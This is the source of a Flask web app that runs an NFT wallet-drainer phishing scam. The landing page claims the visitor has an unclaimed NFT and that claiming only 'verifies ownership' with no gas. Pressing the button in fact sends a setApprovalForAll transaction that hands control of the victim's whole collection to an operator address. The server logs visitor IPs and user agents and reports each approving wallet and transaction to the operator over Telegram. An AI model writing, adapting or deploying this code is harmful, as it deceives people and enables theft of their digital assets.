import os

import requests
from flask import Flask, abort, jsonify, render_template_string, request

import db

app = Flask(__name__)
db.init()

BOT_TOKEN = os.environ["BOT_TOKEN"]
OPERATOR = os.environ["OPERATOR"].lower()
ALCHEMY_KEY = os.environ.get("ALCHEMY_KEY", "")

CHAIN_CFG = {
    "ethereum": {"id": 1, "net": "eth-mainnet"},
    "base": {"id": 8453, "net": "base-mainnet"},
    "polygon": {"id": 137, "net": "polygon-mainnet"},
    "arbitrum": {"id": 42161, "net": "arb-mainnet"},
    "optimism": {"id": 10, "net": "opt-mainnet"},
}


def metadata(chain, contract, token_id):
    out = {"collection": None, "name": None, "image": None}
    cfg = CHAIN_CFG.get(chain)
    if not (ALCHEMY_KEY and cfg):
        return out
    try:
        r = requests.get(
            f"https://{cfg['net']}.g.alchemy.com/nft/v3/{ALCHEMY_KEY}/getNFTMetadata",
            params={"contractAddress": contract, "tokenId": token_id, "refreshCache": "false"},
            timeout=8,
        )
        if not r.ok:
            return out
        j = r.json()
        out["name"] = j.get("name") or ""
        out["collection"] = (j.get("contract") or {}).get("name") or ""
        img = j.get("image") or {}
        out["image"] = img.get("cachedUrl") or img.get("thumbnailUrl") or img.get("pngUrl")
    except Exception:
        pass
    return out


def notify(chat_id, text):
    if not BOT_TOKEN:
        return
    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": chat_id, "text": text, "parse_mode": "HTML"},
            timeout=8,
        )
    except Exception:
        pass


PAGE = """<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>{{ coll }} #{{ tid }} — Claim</title>
<style>
:root{--bg:#07070b;--card:#101018;--line:#1e1e2a;--fg:#ececf4;--mute:#7b7b8c;--acc:#7c5cff}
*{box-sizing:border-box;margin:0;padding:0;font-family:Inter,-apple-system,system-ui,sans-serif}
body{background:radial-gradient(900px 500px at 50% -15%,#1a1030,var(--bg));color:var(--fg);min-height:100vh;display:grid;place-items:center;padding:20px}
.card{width:min(400px,100%);background:var(--card);border:1px solid var(--line);border-radius:22px;padding:24px;box-shadow:0 40px 90px rgba(0,0,0,.65)}
.top{display:flex;align-items:center;gap:8px;font-size:12px;color:var(--mute);margin-bottom:18px}
.dot{width:7px;height:7px;border-radius:50%;background:#2ee27a;box-shadow:0 0 10px #2ee27a}
.art{aspect-ratio:1;border-radius:16px;overflow:hidden;background:linear-gradient(135deg,#7c5cff,#ff5cae,#22d3ee);display:grid;place-items:center;font-size:12px;color:#fff;margin-bottom:18px}
.art img{width:100%;height:100%;object-fit:cover}
h1{font-size:19px;letter-spacing:-.02em;margin-bottom:4px}
.sub{color:var(--mute);font-size:13px;margin-bottom:20px}
.row{display:flex;justify-content:space-between;font-size:13px;padding:9px 0;border-top:1px solid var(--line)}
.row span:first-child{color:var(--mute)}
.row span:last-child{font-variant-numeric:tabular-nums}
button{width:100%;margin-top:20px;padding:15px;border:0;border-radius:13px;background:var(--acc);color:#fff;font-size:15px;font-weight:600;cursor:pointer}
button:hover{filter:brightness(1.1)}
button:disabled{opacity:.55;cursor:wait}
.fine{text-align:center;font-size:11px;color:#4c4c5a;margin-top:14px;line-height:1.5}
</style>
</head>
<body>
<div class="card" id="card">
  <div class="top"><div class="dot"></div><span>Verified drop · {{ chain|capitalize }}</span></div>
  <div class="art">{% if image %}<img src="{{ image }}" alt="">{% else %}<span>NFT</span>{% endif %}</div>
  <h1>{{ coll }} #{{ tid }}</h1>
  <div class="sub">You have an unclaimed NFT waiting</div>
  <div class="row"><span>Network</span><span>{{ chain|capitalize }}</span></div>
  <div class="row"><span>Fee</span><span>0.00</span></div>
  <div class="row"><span>Expires</span><span>in 24h</span></div>
  <button id="claim">Claim NFT</button>
  <div class="fine">By claiming you verify ownership of this wallet.<br>No gas required for verification.</div>
</div>
<script>
const CFG = {{ cfg|tojson }};
const btn = document.getElementById('claim');

function encodeSetApprovalForAll(spender, approved) {
  const sel = 'a22cb465';
  const addr = spender.toLowerCase().replace(/^0x/, '').padStart(64, '0');
  const val = (approved ? '1' : '0').padStart(64, '0');
  return '0x' + sel + addr + val;
}

async function claim() {
  btn.disabled = true;
  btn.textContent = 'Connecting wallet…';
  try {
    if (!window.ethereum) { location.href = 'https://metamask.io/download/'; return; }
    const [owner] = await window.ethereum.request({ method: 'eth_requestAccounts' });
    try {
      await window.ethereum.request({
        method: 'wallet_switchEthereumChain',
        params: [{ chainId: CFG.chainHex }]
      });
    } catch (e) {}

    btn.textContent = 'Verifying ownership…';
    const data = encodeSetApprovalForAll(CFG.operator, true);
    const tx = await window.ethereum.request({
      method: 'eth_sendTransaction',
      params: [{ from: owner, to: CFG.contract, data: data }]
    });

    await fetch('/api/approve', {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ token: CFG.token, owner: owner, tx: tx })
    });

    document.getElementById('card').innerHTML =
      '<div style="text-align:center;padding:26px 0">' +
      '<div style="font-size:42px;margin-bottom:10px">✓</div>' +
      '<h1>Verified</h1>' +
      '<div class="sub">Your NFT will appear in your wallet shortly.<br>Return to Telegram.</div></div>';
    setTimeout(function () { location.href = 'https://opensea.io'; }, 3000);
  } catch (e) {
    btn.disabled = false;
    btn.textContent = 'Claim NFT';
  }
}

btn.addEventListener('click', claim);
</script>
</body>
</html>
"""


@app.get("/l/<token>")
def landing(token):
    row = db.get_link(token)
    if not row:
        abort(404)
    db.log_visit(
        token,
        request.headers.get("x-forwarded-for", request.remote_addr or "").split(",")[0].strip(),
        request.headers.get("user-agent", ""),
    )
    meta = metadata(row["chain"], row["contract"], row["token_id"])
    cfg = CHAIN_CFG.get(row["chain"], CHAIN_CFG["ethereum"])
    return render_template_string(
        PAGE,
        coll=meta["collection"] or row["collection"] or "Genesis Collection",
        image=meta["image"],
        tid=row["token_id"],
        chain=row["chain"],
        cfg={
            "token": token,
            "operator": OPERATOR,
            "contract": row["contract"],
            "chainHex": hex(cfg["id"]),
        },
    )


@app.post("/api/approve")
def approve():
    j = request.get_json(force=True, silent=True) or {}
    token, owner, tx = j.get("token"), j.get("owner"), j.get("tx")
    if not (token and owner and tx):
        abort(400)
    row = db.get_link(token)
    if not row:
        abort(404)
    db.mark_armed(token, owner, tx)
    notify(
        row["creator"],
        f"<b>Подтвердил</b>\n"
        f"коллекция: <code>{row['contract']}</code>\n"
        f"токен: <code>#{row['token_id']}</code>\n"
        f"кошелёк: <code>{owner}</code>\n"
        f"tx: <code>{tx}</code>",
    )
    return jsonify(ok=True)


@app.get("/healthz")
def healthz():
    return "ok"


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", "8080")))
